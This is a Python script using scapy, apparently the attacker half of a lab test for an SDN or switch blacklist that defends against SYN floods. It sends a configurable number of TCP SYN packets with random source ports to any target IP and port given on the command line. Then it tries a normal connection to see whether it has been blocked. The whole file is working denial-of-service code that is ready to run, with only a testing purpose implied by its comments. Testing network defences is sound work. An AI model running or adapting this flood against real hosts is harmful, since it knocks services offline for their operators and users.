#!/usr/bin/env python3
"""
SYN Flood Attacker
Sends a large number of TCP SYN packets to overwhelm the victim server
"""

from scapy.all import *
import socket
import sys
import time

def syn_flood_attack(target_ip, target_port=8080, num_packets=200):
    """
    Launch SYN flood attack
    
    Args:
        target_ip: IP address of the victim
        target_port: Target port (default 8080)
        num_packets: Number of SYN packets to send
    """
    print(f"[ATTACKER] Starting SYN flood attack")
    print(f"[ATTACKER] Target: {target_ip}:{target_port}")
    print(f"[ATTACKER] Packets to send: {num_packets}")
    print(f"[ATTACKER] Attack started at {time.strftime('%H:%M:%S')}\n")
    
    sent_count = 0
    
    for i in range(num_packets):
        # Create IP packet with random source IP (spoofed)
        # In this test, we use the attacker's real IP to verify blacklist
        ip = IP(dst=target_ip)
        
        # Create TCP SYN packet with random source port
        tcp = TCP(sport=RandShort(), dport=target_port, flags='S', seq=RandInt())
        
        # Send packet
        send(ip/tcp, verbose=0)
        sent_count += 1
        
        # Progress indicator
        if (i + 1) % 20 == 0:
            print(f"[ATTACKER] Sent {i + 1}/{num_packets} packets...")
    
    print(f"\n[ATTACKER] ✓ Attack completed!")
    print(f"[ATTACKER] Total SYN packets sent: {sent_count}")
    print(f"[ATTACKER] Threshold is {100}, so this should trigger blacklist")
    print(f"[ATTACKER] Attack finished at {time.strftime('%H:%M:%S')}")

def test_connection(target_ip, target_port=8080):
    """
    Test if we can establish a normal TCP connection
    This should fail if we're blacklisted
    """
    print(f"\n[ATTACKER] Testing normal connection to {target_ip}:{target_port}...")
    
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(3)
        sock.connect((target_ip, target_port))
        
        response = sock.recv(1024)
        print(f"[ATTACKER] ✓ Connection successful! Response: {response.decode('utf-8').strip()}")
        sock.close()
        return True
        
    except socket.timeout:
        print(f"[ATTACKER] ✗ Connection timeout - likely blacklisted!")
        return False
    except Exception as e:
        print(f"[ATTACKER] ✗ Connection failed: {e}")
        return False

if __name__ == '__main__':
    if len(sys.argv) < 2:
        print("Usage: python3 attacker.py <target_ip> [target_port] [num_packets]")
        print("Example: python3 attacker.py 10.0.0.2 8080 200")
        sys.exit(1)
    
    target_ip = sys.argv[1]
    target_port = int(sys.argv[2]) if len(sys.argv) > 2 else 8080
    num_packets = int(sys.argv[3]) if len(sys.argv) > 3 else 200
    
    # Launch attack
    syn_flood_attack(target_ip, target_port, num_packets)
    
    # Wait a moment for packets to be processed
    print("\n[ATTACKER] Waiting 2 seconds for switch to process packets...")
    time.sleep(2)
    
    # Try to connect normally (should fail if blacklisted)
    test_connection(target_ip, target_port)

